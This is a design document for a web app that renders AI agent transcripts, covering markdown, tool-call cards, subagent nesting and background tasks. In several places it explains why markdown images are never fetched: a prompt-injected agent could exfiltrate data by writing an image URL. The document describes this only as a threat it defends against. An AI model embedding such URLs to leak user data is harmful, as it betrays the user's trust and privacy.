# Transcript rendering

Covers: `transcript-markdown-rendering`, `tool-call-structured-input`, `subagent-transcript`.

## Purpose

How everything in the transcript is drawn: text, tool calls, and subagent runs.

- **Markdown rendering** — every transcript item's text goes through the same `Markdown`
  component with a shared compact rhythm. A bubble is reserved for user prompts only — agent
  output (answers, tool summaries) renders unwrapped, flush-left, borderless. An image in that
  markdown is never loaded: it renders as a placeholder a click can open, because a fetch on
  render would let a prompt-injected agent exfiltrate data just by writing an image URL.
- **Structured tool input** — replace the raw `JSON.stringify(tool.input)` dump every transcript
  tool card used to show (both in the collapsed row's one-liner and in the expanded body) with a
  per-tool structured field list. Raw JSON stays reachable behind an explicit toggle rather than
  being deleted, since tool input shapes are free-form and unbounded (arbitrary MCP tools, an SDK
  type that gains fields before this code knows about them). Two tool kinds get further,
  kind-specific treatment on top of the shared field list: a call with a diff to show (a
  successful edit) drops its expand affordance entirely, and a settled (answered, non-error)
  `AskUserQuestion` drops the row entirely and renders as just the read-only option-card review the
  live prompt uses — always visible, never behind a chevron, isolated from tool grouping and
  turn-folding so it always sits as its own top-level transcript item.
- **Subagent nesting** — attribute SDK messages to the agent that actually produced them, and
  render a subagent spawn as a run (agent identity and description first) instead of a bare tool
  badge. The harness already runs the Claude Code preset with `settingSources: ['user','project']`
  and no `allowedTools` restriction, so the spawn tool is live and `.claude/agents/` definitions
  load — a prompt can spawn subagents (Explore, Plan, custom agents) exactly like Claude Code's
  CLI. Every SDK message carries `parent_tool_use_id` when it was produced by such a subagent.
  This nests a subagent's transcript under its spawning card instead of flattening it into the
  main agent's stream, excludes subagent messages from every piece of main-agent state (context
  usage, workflow step output, turn summaries), and gives the spawning card its own header,
  container, and agent-identity badge — its glyph shared with the live `ActivityRow` via one lookup
  so a running agent and the card that replaces it always match.
- **Files to the library** — a file named in a reply (its chip or its strip tile) can be dragged
  onto the Assets button, which adds it to Assets; see [gen-ai](gen-ai.md).

## Entry points

- `web/src/components/Transcript.tsx` (`Item`, `case 'user'` and `case 'assistant'`)
- Any expanded tool card in the transcript (`web/src/components/ToolCallCard.tsx`)
- A settled `AskUserQuestion` call, rendered bare as its own top-level review — no chevron, never
  grouped or folded away; before it was deduped this coexisted with a separate "Claude asked"
  summary below it, which still appears for a denied/expired question
- A prompt that causes the agent to spawn a subagent (e.g. "use the Explore agent to map
  server/src")
- `web/src/lib/transcript.ts` (`buildTranscript`) — nests rendering; also dedupes the
  per-turn `system`/`init` row and drops noisy workflow markers before render (see
  "Noise reduction" below)
- `server/src/sessions.ts` (`handleWorkerEvent`, `collectTurns`, `scanTurnActivity`) — excludes
  subagent messages from main-agent state

## Files

- `web/src/components/Transcript.tsx` — user bubble renders `<Markdown text={item.text} />`;
  agent text (`case 'assistant'`, streaming) renders the same component with no wrapping `Paper`;
  `isRedundant` (drops a resolved `AskUserQuestion` permission item once its tool card carries the
  same information); `Item`'s `renderNested` closure passed to `ToolGroup`
- `web/src/components/StepPromptHeader.tsx` — header row of a workflow step's opening bubble: the
  step pill, and a collapsed `Prompt` preview of the full prompt the step sent (see
  [workflow-step-lifecycle](workflow-step-lifecycle.md#step-prompt-in-the-transcript))
- `web/src/components/Markdown.tsx` — shared renderer (`remarkGfm`, `rehypeColorSwatches`,
  `rehypeFilePaths`, `rehypeHighlight`); its `img` component renders `MarkdownImage`, and both
  link branches wrap their children in `MarkdownLinkContent`
- `web/src/components/MarkdownImage.tsx` — `MarkdownImage` (the never-loaded placeholder chip),
  `MarkdownLinkContent`
- `web/src/lib/markdownImage.ts` — `markdownImageTarget`, `MarkdownImageTarget`: what a click on
  the placeholder may open, decided without loading anything; `markdownLinkPath` — a link's
  file target (with `#L` line fragment), or null for URLs and in-page anchors
- `web/src/index.css` — `.md-body` compact spacing vars, `.md-body pre code` wrap rules,
  `.md-table-wrap` horizontal-scroll wrapper for GFM tables, `.tx-row`/`.tx-streaming`
  borderless-row and caret styling, `.tx-static` (cursor-only change for a non-expandable row),
  `.tx-task`
- `web/src/lib/toolFields.ts` — `toolFields`, `toolSummary`, `parseQuestionAnswers`,
  `matchAnswerToOptions`, `BODY_CAP`
- `web/src/components/ToolCallCard.tsx` — `ToolFields`, `RawInput`, the `expandable` gate, the
  one-liner (`toolSummary`); branches to `TaskHeader`/`TaskBody` for a spawn call, `.tx-task`
  container class, nested action count; a settled `AskUserQuestion` short-circuits before any of
  that and returns bare `QuestionReview`
- `web/src/components/QuestionPrompt.tsx` — `OptionCard`'s `readOnly` mode, `QuestionReview`
- `shared/types.ts` — `subagentParentId`
- `server/src/sessions.ts` — `handleWorkerEvent` (context-usage gate), `collectTurns`
  (turn-output scan), `scanTurnActivity` (turn-summary scan, extracted from `summarizeTurn`)
- `web/src/lib/transcript.ts` — `ToolBlock.children`, `ToolBlock.background`,
  `LiveActivity.subagent` / `subagentType`, `Sink`, `sinkFor`, `buildTranscript`, `isQuestionTool`,
  `reuseTool`'s `background` compare, the `system-init` model-dedup tracker, `ResultItem`
- `web/src/lib/format.ts` — `formatDuration`, `formatSpendUsd` (shared by the turn-header
  cost/duration chips and the top-level result meta line; see [usage-and-cost](usage-and-cost.md))
- `web/src/lib/agents.ts` — `isAgentTool`, `parseTaskInput`, `agentMeta`, `MAIN_AGENT_META`,
  `taskFlags`
- `web/src/components/TaskCall.tsx` — `TaskHeader` (badge + description + flags), `TaskBody`
  (prompt disclosure)
- `web/src/components/ToolGroup.tsx` — forwards `renderNested` to `ToolCallCard`
- `web/src/components/ActivityRow.tsx` — renders the same `agentMeta`/`MAIN_AGENT_META` glyph the
  settled card will use (dimmed, no spinner; the phase label shimmers via `.lines-shimmer-text`). In step mode it is the in-progress checklist row's markup, so the two swap without moving the text.

- `web/src/lib/turnSteps.ts` — `turnSteps` (steps and passthrough entries for one turn), `taskCarries`
  (open tasks each turn starts with), `narrationLabel`, `TurnStep`, `TurnPassthrough`, `TurnEntry`,
  `TaskState`; pure, runtime-importing only `toolFields` and `mcpTools` plus types
- `web/src/lib/mcpTools.ts` — `parseMcpToolName`, `humanizeToolName`, `mcpProvider`, `mcpToolTitle`,
  `mcpGroupKey`: an MCP tool's `mcp__<server>__<tool>` name as a provider and a readable tool name
- `web/src/components/McpToolLabel.tsx` — `McpToolLabel` (dimmed provider, tool name) and
  `McpLogo`, shared by the tool card, the checklist and the context popover. Logos are bundled
  `simple-icons` brand paths, never fetched (a favicon fetch would tell a third party which services
  the user works with); a brand too dark or light for the theme renders in `currentColor`, and a
  provider with no logo gets a neutral plug
- `web/src/components/TurnChecklist.tsx` — `TurnChecklist` and its `StepRow` (expand state, status
  icon, action count and diff totals). An MCP step's row shows the provider logo in place of the status
  icon, with the status as a small corner badge (spinner, check, `!`); passthrough items draw
  through `Transcript`'s `Item`
- `web/src/components/Reveal.tsx`, `web/src/components/CrossfadeLine.tsx`,
  `web/src/components/ShimmerText.tsx` — the motion primitives: grow-in, text crossfade, clock-synced shimmer
- `web/src/lib/useChangeKey.ts` — a counter that moves only on a real change after mount
- `web/src/lib/activityHandoff.ts` — what the activity row shows, so the checklist row replacing it can start on the same text and glyph
- `web/src/lib/transcript.ts` (`foldAgentTurns`) — a lone tool group folds into a card; trailing
  streaming text splits out beside the card, as the finished answer does. A group made only of `ExitPlanMode`
  calls does not end that search, so text written right before a plan card shows above it; an edit or another tool
  after the text still folds it
- `server/src/sessions.ts` — `TASK_LIST_PROMPT` (task list and Bash `description` section) and
  `CLAUDE_CODE_ENABLE_TODO_TOOLS` in `buildQueryOptions`
## Symbols

- `Markdown` — shared renderer, used by both the user bubble and unwrapped agent text
- `MarkdownImage` — every markdown image, as a dashed placeholder chip showing the alt text and
  where it points (the host for a URL, the path for a file) with the full address in its tooltip;
  never an `<img>`
- `MarkdownLinkContent` — a context wrapper on a link's children, so an image used as a link's
  label (a README badge) renders as an inert chip inside that one link instead of a second,
  nested anchor
- `markdownImageTarget(src, base)` — pure classifier: `url` (http(s), absolute or
  protocol-relative, with its host), `path` (no scheme and no `//`; query/fragment dropped,
  percent-decoded), or `none` (empty, a bare `#fragment`, or any other scheme)
- `.md-body` — CSS scope overriding Mantine `Typography` spacing/heading vars for a compact
  rhythm
- `.md-body pre code` — CSS controlling code-block overflow behavior
- `.tx-row` / `.tx-streaming` — borderless hover row and streaming-caret classes shared by the
  transcript's collapsible rows. The transcript's side padding is on the scroll viewport's content,
  not the `ScrollArea` root, so a row's hover background, which overhangs that padding, is never
  clipped by the viewport's `overflow-x: hidden`
- `toolFields(tool): ToolField[]` — classifies every input key: the first hit of the priority
  list `command → file_path → pattern → url → description` becomes the `primary` field; remaining
  strings become `text` (short/single-line) or `code` (multiline or >200 chars); booleans/numbers
  become `text`; objects/arrays collapse to a single capped `json` field. Never assumes a shape —
  every branch is `typeof`-guarded
- `toolSummary(tool): string` — the collapsed row's one-liner, built from the same field list
  (`AskUserQuestion` instead summarizes its first question text); this replaced the old
  `summarizeInput`'s `JSON.stringify` fallback
- Codex calls read like Claude's. A shell command is shown without its `zsh -lc` wrapper and labelled
  by its first command (`Read`, `Search for`, `List`, `Write`, otherwise `Run …`). A codex `ApplyPatch`
  is `Edit`, `Write` or `Delete` by what it does to its files, shows each file's diff in the body, and
  counts its `+` and `−` lines in the totals; `ViewImage` is `View`. Stored tool names do not change, and
  labels are computed when drawn, so old transcripts read the same way. The shell reading is in
  `shared/shellCommand.ts`.
- `BODY_CAP` (6000 chars) — shared cap on every rendered value (a field, the raw JSON, a tool
  result, a spawn prompt) so a large input can't stall first paint
- `parseQuestionAnswers(result)` — an `AskUserQuestion` result is prose (`Your questions have
  been answered: "Q"="A", …`), not JSON; this extracts only the answer side of each pair with a
  regex, since a question's own text can contain unescaped quotes
- `matchAnswerToOptions(answer, labels)` — a multi-select answer is comma-joined, but an option
  label can itself contain a comma; this matches labels longest-first and strips them from the
  string as it goes, so what's left over is what was typed into "Other…"
- `QuestionReview` — renders an answered/denied `AskUserQuestion` call using `OptionCard` in
  `readOnly` mode: the exact cards the live prompt offered, with what was picked still checked and
  everything else dimmed
- `isQuestionTool(name)` — true for `'AskUserQuestion'`; used to isolate the call into its own
  single-tool group at every grouping level and to mark that group a `foldAgentTurns` boundary
- `subagentParentId(msg)` — pure predicate; returns the owning spawn call's id, or `null` for
  main-agent messages
- `Sink` / `sinkFor(parentId)` — per-agent assistant-message accumulator (`items`, `openGroup`,
  `lastText`) used while building the transcript; the main agent and each subagent get their own,
  so concurrent subagents can't merge into one tool group
- `ToolBlock.children` — a spawn block's nested `TranscriptItem[]`, populated by its subagent's
  sink
- `ToolBlock.background` / `TaskItem` / `openTasks` — a background task resolves onto its
  launching tool card (`ToolBlock.background`) when `task_started` names one by `tool_use_id`, and
  only falls back to the standalone `TaskItem` row when it doesn't; `openTasks` is the
  `taskId`-keyed map that resolves whichever of the two in place when the matching
  `task_notification` lands. See [background-tasks](background-tasks.md), which also covers the
  `Composer`/sidebar/alert surfaces this doc doesn't
- `scanTurnActivity(events)` — pure; the tool-call/error/final-text scan behind the turn summary,
  subagent-excluded
- `isAgentTool(name)` — true for `'Agent'` or `'Task'`; the harness names the spawn tool `Agent`,
  the SDK's own types/docs call it `Task`, and persisted transcripts contain both, so every
  consumer matches on this rather than one literal
- `parseTaskInput(input)` — defensively parses a spawn call's input into `{description, prompt,
  subagentType, model, background, name, mode, isolation}`; every field is `typeof`-guarded and a
  missing `description` falls back to the prompt's first line, never throws
- `agentMeta(subagentType)` / `MAIN_AGENT_META` — the single source of truth for an agent's badge
  icon and colour; `TaskHeader` reads both, `ActivityRow` reads only the icon
- `.lines-shimmer-text` (`web/src/index.css`) — the highlight sweep over `ActivityRow`'s phase
  label; disabled under `prefers-reduced-motion`
- `taskFlags(call)` — the non-default options on a spawn call (`background`, `isolation`,
  non-default `mode`) as tooltipped icons; empty when the call has none. `call.background` is
  fed at the `TaskHeader` call site from `tool.background != null` (the matched
  `task_started`/`task_notification` state), not from `parseTaskInput`'s own
  `input.run_in_background === true` alone — that input field is absent from every real
  backgrounded call observed in practice, so the flag would never render without this

- `turnSteps` — a folded turn's items as checklist entries; when the turn keeps a task list, its rows are the tasks
- `taskCarries` — the open tasks each folded turn starts with, keyed by turn; an unchanged carry is the same array
- `TurnChecklist` — the checklist body of a Compact-level turn card
- `Reveal`, `CrossfadeLine`, `ShimmerText`, `useChangeKey` — the checklist's motion primitives
- `recordActivity`, `clearActivity`, `activityOnScreen` — the activity-row hand-off

## Data flow

`buildTranscript` may see only a suffix of a session's events until paged backfill completes (see
[transcript-performance](transcript-performance.md)), so derivations that look across turns are
transient until then and fix themselves when it does: `CostLineage` (the first result card in a page
shows the running total rather than its growth), the `sessionPlanWrite` fallback for a cross-turn
ExitPlanMode, `lastInitModel` de-duplication, and background tasks opened in older history. Pages
are aligned to `user` events, which removes the turn-scoped cases.

### Text

`TranscriptItem` (`user.text` or `assistant.blocks[].text`) → `Markdown` → `ReactMarkdown` +
`remarkGfm` (tables, strikethrough, task lists, footnotes, autolink literals) + rehype plugins
(syntax highlight, file-path links, color swatches) → rendered inside the user `Paper` bubble, or
directly (no wrapper) for agent text.

Images never become `<img>` elements from the web. `Markdown`'s `img` component renders `MarkdownImage`, which
asks `markdownImageTarget` what the source points at. A web address draws a placeholder chip and is never
fetched. A file on the machine becomes a file chip (below). A click on a placeholder is a deliberate
navigation: an http(s) URL opens in a new tab (`target="_blank"`, `rel="noopener noreferrer"`). `onLinkClick`
takes over when the host routes links itself (the [docs-reader](docs-reader.md)). A link to `/session/<id>`
renders as a live session pill instead (see [parallel-session-awareness](parallel-session-awareness.md)). A source
with nothing to open (`none`), or an image that is itself a link's label (`MarkdownLinkContent`), renders as an
inert chip. Loading inline on click is deliberately not offered.

### File chips and strip

A file named in a reply (a `file-link` from `rehypeFilePaths`, a markdown link to a path, or a local image) is a
`FileChip`: the same box, font and spacing as a session chip, with a small mark before the name. A picture or
clip shows a tiny preview of itself; other files show an icon, a folder shows a folder icon. A chip that
can be previewed has a hover card (`FileCard`), mounted on first hover and never on touch. A phone has no
hover, so a tap opens the file.

Settled assistant replies set a `strip` on `Markdown`. `rehypeFileStrip` (last in the plugin list) gathers the
local media files the reply names and appends one `FileStrip` at its end: a row of square tiles that
scrolls sideways, four to fill the width and never narrower than 150 px, so a phone scrolls; it sits under a line that folds it.
A tile and a file card's picture show the whole file inside its square, with bars where it is not square;
a chip's mark stays cropped. Folding is kept per reply in `localStorage`. Streaming text,
plans, permission cards, user bubbles and documents do not get a strip; their chips show icons instead of
loading pictures. Previews are read by `filePreview` through the bridge (see
[file-routes-over-ws](file-routes-over-ws.md)); a chip or tile that cannot be shown leaves the strip or shows
an icon, and nothing else changes.

### Tool cards

`ToolCallCard` computes `isTask`/`isQuestion` alongside the existing `editTool` check. For an
edit tool with a diff and no error, `expandable` is false: no chevron, no click/keyboard toggle,
just a dimmed dot in that 13px slot so the badge column still lines up with every other row — the
Monaco diff button already covers what the body would show. `PermissionPrompt`'s plan-approval row
uses the same dot when there is no plan to expand. Every other tool card's body renders `ToolFields`
(for a spawn call, `TaskBody`'s prompt disclosure instead; for a pending or errored
`AskUserQuestion`, `QuestionReview` instead), followed by an always-present `RawInput` toggle that
lazily serializes `tool.input` only once opened. The field the row's one-liner already showed is
dropped from the body unless it needed its own code block (a Bash heredoc, a Write's content) —
showing a Read's path twice, once in the badge row and again in the body, would be pure
duplication.

A settled `AskUserQuestion` (answered, not pending, not an error, with a non-empty `questions`
array) skips all of that: `ToolCallCard` returns bare `QuestionReview` before building the row at
all — no badge, no chevron, no `Collapse`, nothing to click. A pending question keeps the ordinary
collapsible card (the live `PermissionPrompt` below it is the interactive copy; an always-open
card here would duplicate it), and so does an error (the result text is the point) or a malformed
call (nothing to review, so the card stays rather than vanishing).

That bare review also never gets buried: `buildTranscript` isolates every `AskUserQuestion` call
into its own single-tool group regardless of the session's tool-grouping level (`isolated =
!groupTools || isQuestionTool(tool.name)`), which `ToolGroup` renders as an ungrouped card since a
one-tool group carries no group chrome. `foldAgentTurns` treats that single-tool question group as
a boundary, the same way it already treats a pending `ExitPlanMode` — so at Compact level the
question always renders as its own top-level item between two folded turn halves, never hidden
inside one.

For `Transcript.tsx`'s permission-item filter: previously just `!data.auto`, it is now
`isRedundant()`, which also drops a `resolution: 'allow'` question — its tool card, via
`QuestionReview`, already shows the full question/answer review. A denied or expired question
keeps its separate "Claude asked" card, since that copy ("re-send your prompt and Claude will ask
again") exists nowhere else, and keeps the ordinary collapsible tool card too (the early-return
only applies to a non-error settled question).

### Removed mock cards

No `propose_ui` card is rendered any more. Old transcripts keep those calls as plain tool rows, and their
`proposal-snapshot` events are ignored.

### Subagents

Worker → bridge: every SDK message (including subagent ones) is forwarded, and — aside from stream
deltas and the ephemeral system subtypes described below — persisted verbatim, `parent_tool_use_id`
included; this predates the feature, so existing transcripts already carry the field and gain
nesting on reload with no migration.

Server (`handleWorkerEvent`): an `assistant` message only updates the live `contextUsage` reading
when `subagentParentId` is null. `collectTurns` skips any `sdk` event with a non-null
`subagentParentId` before scanning for turn output. `summarizeTurn` calls `scanTurnActivity`,
which applies the same skip before building the tool-call list handed to the Haiku summarization
prompt (the spawn call itself survives — it's a main-agent tool use — so the summary still reads
as "spawned an Explore subagent").

Web (`buildTranscript`): one pass over events, routing each `assistant` message through
`sinkFor(subagentParentId(msg))`. A `null` parent id (or a parent id naming a spawn block no
longer in `toolBlocks` — e.g. a truncated transcript) resolves to the main sink; otherwise the
message's items land in `toolBlocks.get(parentId).children`. Tool results (SDK `user` messages)
need no special handling — `toolBlocks` is a flat id-keyed map, so a nested tool's result finds it
by id regardless of which sink created it. `sinks.clear()` on every turn boundary (`user`,
`workflow`, `result`) so a new turn starts with no stale subagent sinks. Live activity
(`stream_event`) resolves `subagentType` from `toolBlocks.get(parentId)?.input.subagent_type` when
the spawning call is already known.

Rendering: `ToolCallCard` detects a spawn call with `isAgentTool(tool.name)` and renders
`TaskHeader` in place of the generic badge+summary — an agent-identity badge (icon + label from
`agentMeta`/`MAIN_AGENT_META`, coloured violet for a subagent, blue for the main agent, red on
error) followed by the call's `description` as the primary text (not dimmed, not monospace), a
cluster of tooltipped flag icons from `taskFlags`, and the nested action count (`actionCount`, with the
full `groupSummary` breakdown in its tooltip). The card
itself gets the `.tx-task` container class (an inset violet accent + tint) so a subagent run reads
as one unit rather than an ordinary row. Expanding the card renders the subagent's own transcript
(via the `renderNested` callback threaded down from `Transcript.Item`), then `TaskBody`'s prompt
disclosure. `ActivityRow` renders the identical `agentMeta`/`MAIN_AGENT_META` glyph while the turn
is still running, so the live row and the card that replaces it always match; on the live row the
icon is dimmed like other transcript icons (subagents included, no agent colour) and there is no
spinner — liveness is shown by a shimmer sweeping the phase label ("Thinking…", "Responding…", …),
while the elapsed counter and the no-output warning stay outside the shimmer. The main agent's row is icon-only (no label prefix) since the session is already known to
be talking to it.

### Background tasks

`buildTranscript`'s `system` switch also handles `task_started` and `task_notification` (both
skipped when the SDK marks a task `skip_transcript: true`; `task_progress`/`task_updated` are
always ignored as too chatty for the inline transcript). `task_started` first looks up the
launching `Task`/`Bash` tool card by `tool_use_id`; found (the common case — the card always
precedes its task), it sets `card.background = { taskId, status: 'running' }` in place rather than
pushing a second row, and registers the card in a `taskId`-keyed `openTasks` map. Not found, it
falls back to opening a standalone `TaskItem` and pushing it, the prior behavior. The matching
`task_notification` resolves whichever `openTasks` holds — the same resolve-in-place idiom
`openCompact` already uses for a compaction span, generalized to a map since background tasks —
unlike a compaction span — can overlap. `reuseTool`'s structural-sharing compare includes
`background.status`/`background.taskId` alongside `result`/`isError`/`snapshot`, since a
notification flipping the status changes none of those other fields — without it the card would
never re-render past `running` on a live session, a bug invisible to a check that starts by
reloading. A backgrounded subagent's own `stream_event` deltas are excluded from the shared
`ActivityRow` state (an early exit keyed on the parent tool block's `background` field), since
letting them through made the row flip between concurrent background agents and contradict the
(correctly labeled) background card. Full detail, plus the server-side tracking and the
composer/sidebar/alert surfaces, live in [background-tasks](background-tasks.md).

### Turn checklist (Compact level)

A folded `agent-turn` card renders its body as a checklist when it has at least one step
(`web/src/lib/turnSteps.ts`, `TurnChecklist.tsx`). A turn with only passthrough items keeps the
flat list. Steps come from one of two sources:

- **The agent's task list.** When a turn calls `TaskCreate`/`TaskUpdate`, each task is one row,
  labelled by its subject (its active form while in progress). Tool calls made while a task is in
  progress sit under its row; the task-tool calls themselves get no row. Work before the first task
  and after the last shows as inferred steps above and below the list. Tasks still open when a turn
  starts carry in from earlier turns (`taskCarries`). The task list is requested per session: the
  CLI's task tools are enabled (`CLAUDE_CODE_ENABLE_TODO_TOOLS`) and a system-prompt section asks for
  one on multi-step work (both in `sessions.ts`). Whether the agent follows it is up to the model.
- **Inferred steps**, otherwise. Narrated text opens a step, labelled by its first sentence with
  markdown and lead-ins ("Let me", "Now") stripped, falling back to the tool label under three words.
  Thinking-only items join the next call's step. An unnarrated tool group splits into one step per
  run of the same tool. A subagent spawn is labelled by its description, a call carrying
  `input.description` by that, file tools by file name, and other tools by a phrase or tool name plus
  input.

Status: `failed` when any tool in the step has `isError`; `active` on the last step while the turn is
live and its card is the transcript's tail (text streaming below the card settles it to done);
`pending` for a listed task not yet started; otherwise `done`. Each row's action count, with the
`groupSummary` breakdown as its tooltip, and its `+N −N` totals come from `actionCount`,
`groupSummary` and `groupDiffTotals`, and the turn's cost
and duration move to the last row. An MCP step labelled by its tool, not narration, carries its
server as `mcpServer` so its logo leads the label.

A row's label keeps its space: the action count is never truncated, and it hides once the row is 480px or
narrower (judged by the row's own width, not the window's), so the count never crowds the label or the
figures. Which tools ran is only in the tooltip and in the opened row.

Passthrough items (a pending permission, a failed or stopped result, an interjection, live
streaming text) render between rows and never inside a step. A successful result gets no entry, and
neither does a result the bridge is re-sending the turn after (`recovering`), which draws nothing. A
step's open state is sticky per session in a module-scope map, and steps start closed.

Motion is per change, never per mount: a live turn's first rows take over the activity row's slot
(`activityHandoff`), status icons and labels crossfade (`CrossfadeLine`), and new rows grow in
(`Reveal`). A reload or scroll back plays nothing. Reduced motion turns it all off.

### Noise reduction

Three read-side reinterpretations — no server change, no change to what is emitted or
persisted, so every existing transcript on disk cleans up on reload too.

**Session-init dedup.** The Claude CLI process restarts for every turn (resumed by
session id) and emits a fresh `system`/`init` message each time. `buildTranscript`
tracks the last init's model in a local variable and only pushes a `system-init` item
when the model differs from the previous one (the first init always pushes, since the
tracker starts unset). A later push — a genuine same-provider model switch mid-session
(`setModel`, opus → sonnet) — carries `changed: true` so `Transcript.tsx` renders
a model-change divider (`from → to`); a first init is no longer rendered at all, so the `session started · <model>` line is gone. A cross-provider switch is unrelated:
that already has its own `ProviderSwitchItem`/`ProviderSwitchMarker`. Side effect: since
`system-init` is a `foldAgentTurns` boundary, dropping the per-turn repeats also drops a
per-turn fold boundary — normal turns are unaffected (`user` is already a boundary and
every turn opens with one), but an interstitial CLI restart with no new prompt now folds
into the turn around it, which is the intended reading.

**Result row becomes a chip, not a row.** A successful (`!isError && !stopped &&
!recovering`) `result` item renders nothing when it is a child of an `agent-turn` card
(Compact level) — the turn's cost and duration are carried by the card (header chips, or the last checklist row when a checklist shows), via
`turnToolStats(turn.items).result` and the shared `formatSpendUsd`/`formatDuration`
(`web/src/lib/format.ts`). At top level (a text-only turn, or Full/Grouped level, where
nothing folds) it renders a small right-aligned dimmed meta line (`$0.42 · 29s`) instead
of a centered "turn done" row. `Item` learns whether it's inside a card from a new
`inTurn` prop, passed by `AgentTurn`'s children map — the same prop-threading pattern
already used for `retryKey`/`activeGroupKey`. A failed or stopped result keeps its centered row
and is still the only mount point for `FailedTurnActions` (Sign in / Skip step / Retry). A failed row
is quieter than before: the reason is dimmed rather than red, and the action buttons are gray; only
the "turn failed" label stays red. A recovering result renders nothing. `estimated` is read per site via
`hasEstimatedSpend(session.costByModel)` with a boolean store selector, matching
`SessionView`'s "last turn" figure — see [usage-and-cost](usage-and-cost.md).

**Workflow-marker allowlist.** `isNoisyWorkflowMarker(data)` (next to `isRedundant`,
same `built` filter in `Transcript.tsx`) drops every workflow marker except `started`,
a failure park (`waiting-approval` with `failed === true` or a non-empty
`missingOutputs`), and `workflow-done`. Plain `waiting-approval`, `approved`,
`retried`, and `interrupted` are filtered out — the `WorkflowStepper` above the
transcript and the approve card already carry that state live, and a step used to cost
up to three divider rows. A step's `started` marker still reaches the item list, but it
renders as an invisible scroll anchor rather than a divider: the step's opening bubble
names the step. Filtered post-`buildTranscript`, not rendered as `null` and
not suppressed at emission: the tail-window budget and the "Show earlier messages (N)"
count stay honest, and the group/text/plan resets a `'workflow'` event performs during
the build (see the `case 'workflow'` reset block) are unaffected. `WorkflowMarker`'s
label branches for the dropped events were removed along with them. See
[workflow-step-lifecycle](workflow-step-lifecycle.md) for what still reads `started`
(the stepper's scroll anchor) and what the server still stores regardless of what
renders.

### Persisted-event filter

Not every SDK message the bridge forwards live is written to the transcript file. Stream deltas
never were (see `reconcileItems` note below); as of this feature, a module-level
`EPHEMERAL_SYSTEM_SUBTYPES` set in `server/src/sessions.ts` (`task_progress`, `task_updated`,
`thinking_tokens`, `status`, `hook_started`, `hook_response`) is excluded from disk too, in
`handleWorkerEvent`'s `persist` gate — these subtypes are still broadcast live (so the client's
`lastEventAt` freshness clock stays honest through long silences) but nothing in `buildTranscript`
or elsewhere reads them back from a reloaded transcript, and they made up roughly half of every
transcript file's lines. One subtype is exempted from the drop: a `system/status` message carrying
a `compact_result` field is the authoritative compaction verdict and is always persisted, matching
the separate durable `context-compact` event this doc's compaction handling already relies on.

### Plan side-chat on a plan card

`'plan-chat'` events have no row of their own. `buildTranscript` attaches them to the permission
item for the ExitPlanMode card they name, so the card's chat history is part of that item. A partial
answer replaces the previous partial for the same question, and `reuseItem` compares the attached
list so the card re-renders as the chat grows. Compaction spans let these events through, since
they belong to the card and not to the compaction.

### Suggested replies

A `reply-suggestions` event (see [suggested-replies](suggested-replies.md)) is written after a turn that
left the agent waiting. Its row sits after the workflow question and before the activity row, is not a transcript
item of its own, and is shown only while it still applies to the last result. Older clients ignore the event kind.

## Dependencies

- `remark-gfm` — the remark-side plugin enabling GFM (tables, strikethrough, task lists,
  footnotes, autolink literals); otherwise nothing beyond the existing `Markdown` component and
  its rehype plugin chain for text.
- `.claude/agents/` reaches sessions through `settingSources`, matching how the whole Claude Code
  preset is inherited — there is no separate `agents` option in `buildQueryOptions`.
- The spawn tool is auto-allowed by `server/src/autoGuard.ts`, so a spawn never prompts.
- [context-window](context-window.md) — the fallback context-usage reading the subagent gate
  applies to.

## Tests

- No test infrastructure covers `Transcript`/`Markdown` rendering, `buildTranscript`'s sink
  routing, or the nested rendering — `web/` has no test infrastructure.
  `toolFields`/`toolSummary`/`parseQuestionAnswers`/`matchAnswerToOptions` were exercised manually
  against real persisted transcript strings during development. Verification is otherwise manual:
  expand a Bash/Read/Edit/Grep/WebFetch/MCP card and confirm a field list instead of JSON, confirm
  the raw-input toggle reproduces byte-identical JSON, confirm a successful edit has no chevron,
  and spawn a subagent to confirm nesting, live label/icon/colour match, agent badge on reload,
  context ring, and reload back-compat. For `AskUserQuestion`: confirm an answered question shows
  the option cards already picked with no click needed, no chevron, and no separate "Claude asked"
  card below it (exactly one review on screen); confirm it sits as its own top-level item between
  two folded turns at Compact level; confirm a still-pending question stays an ordinary collapsed
  card with the live `QuestionPrompt` as the only interactive copy; confirm a denied/expired
  question is unchanged (collapsible card plus the separate "Claude asked" re-send card); confirm
  the placement and open state survive a tool-grouping-level switch and a page reload.
- `server/src/sessions.turns.test.ts` — a subagent's final text landing after the main agent's
  does not become the turn output; a subagent's `ExitPlanMode`/plan-file write does not turn an
  ordinary turn into a plan turn; `scanTurnActivity` drops a subagent's tool calls while keeping
  its parent spawn call and the main agent's final text. These build spawn inputs with only
  `subagent_type` + `description` — exactly the degraded path `parseTaskInput` must handle.
- `server/src/sessions.context.test.ts` — `subagentParentId` recognizes a subagent message and
  returns `null` for a main-agent one; documents the gate `handleWorkerEvent` applies (the
  extractor itself is agent-agnostic).
- `server/src/markdownImage.test.ts` — `markdownImageTarget`, run from the server's runner (the
  only one the repo has): an http(s) image is a URL shown by its host; a protocol-relative one is
  remote, never a path; the page's own origin gets no exemption; relative, rooted and `~` paths
  are files, decoded with query/fragment dropped and a malformed escape kept as written; empty,
  `mailto:` and `#fragment` sources have nothing to open.
- `server/src/sessions.backgroundTasks.test.ts` — covers the `EPHEMERAL_SYSTEM_SUBTYPES` persist
  filter (broadcast but absent from `store.loadTranscript`, with the `compact_result` exemption and
  `task_started`/`task_notification` still landing on disk); see
  [background-tasks](background-tasks.md) for the rest of that file's coverage.

- `server/src/turnSteps.test.ts` — step grouping (narration plus tools, silent tool runs, spawn and
  description labels, file-tool phrases), status rules including the live tail, passthrough items
  not swallowed, stable keys under appends, task-list rows and carries, a successful result getting no
  entry, and `foldAgentTurns` keeping a lone tool group and trailing streaming text.
- `server/src/sessions.spawn.test.ts` — every turn enables the CLI task tools and appends the task-list section.

## Business rules

- User and agent text render markdown (headings, code fences, lists, GFM tables, color swatches)
  instead of plain preformatted text; single newlines collapse and raw HTML tags are dropped.
- A markdown image from the web is never fetched — not on render, not on click. It renders as a
  placeholder showing its alt text and where it points (a URL's host up front, so an exfiltration
  attempt reads as one); clicking opens an http(s) URL in a new tab with no opener or referrer. No
  source is exempt: not this app's own origin, and `data:`/`blob:` never reach the renderer, since
  react-markdown's default `urlTransform` empties every scheme but http(s), irc(s), mailto and xmpp.
- A file on the machine is never loaded by the chat itself; it is read through the bridge as a
  small preview only. A picture is drawn to about 480 px, a clip gives one still (or its key frames
  for scrubbing, only while the pointer is on it), a sound gives its shape. Previews load only when a
  settled reply's chip is near the view, one at a time, and are cached per machine and path.
